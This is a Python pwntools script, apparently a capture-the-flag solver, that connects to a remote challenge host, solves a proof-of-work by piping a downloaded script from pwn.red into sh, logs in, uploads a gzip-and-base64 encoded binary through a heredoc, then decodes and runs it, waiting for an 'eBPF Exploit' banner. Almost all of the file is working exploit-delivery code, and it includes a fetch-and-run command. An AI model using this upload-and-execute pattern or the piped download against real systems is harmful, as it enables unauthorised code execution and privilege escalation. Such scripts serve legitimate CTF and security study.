#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'debug'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

# Read and compress exploit
with open("mini", "rb") as f:
    exploit_data = f.read()

compressed = gzip.compress(exploit_data, compresslevel=9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Exploit: {len(exploit_data)} bytes, compressed: {len(compressed)}, encoded: {len(encoded)}")

# Connect
io = remote(HOST, PORT)

# Handle PoW
io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW challenge: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
log.info(f"PoW solution: {solution[:50]}...")
io.sendline(solution.encode())

# Wait for login
io.recvuntil(b"login: ", timeout=120)
log.info("Got login prompt")

io.sendline(b"ctf")
sleep(1)
io.recvuntil(b"$ ")
log.info("Logged in as ctf")

io.sendline(b"cd /tmp")
io.recvuntil(b"$ ")

# Use heredoc for transfer
log.info("Starting transfer...")
io.sendline(b"cat > /tmp/exp.b64 << 'ENDOFFILE'")

# Send in chunks to avoid line too long
chunk_size = 76  # Standard base64 line length
lines = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]

for i, line in enumerate(lines):
    io.sendline(line.encode())
    if i % 500 == 0:
        log.info(f"Sent line {i}/{len(lines)}")

io.sendline(b"ENDOFFILE")
io.recvuntil(b"$ ", timeout=120)
log.info("Transfer complete")

# Verify size
io.sendline(b"wc -c /tmp/exp.b64")
result = io.recvuntil(b"$ ")
log.info(f"File size: {result}")

# Decode
io.sendline(b"base64 -d /tmp/exp.b64 | gunzip > /tmp/exp && chmod +x /tmp/exp")
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"ls -la /tmp/exp")
result = io.recvuntil(b"$ ")
log.info(f"Exploit file: {result}")

# Run
log.info("Running exploit...")
io.sendline(b"/tmp/exp 2>&1")
io.recvuntil(b"=== eBPF Exploit ===", timeout=10)

# Get output
output = io.recvuntil(b"$ ", timeout=60)
print("\n" + "="*50)
print("EXPLOIT OUTPUT:")
print("="*50)
print(output.decode(errors='ignore'))
print("="*50)

io.close()
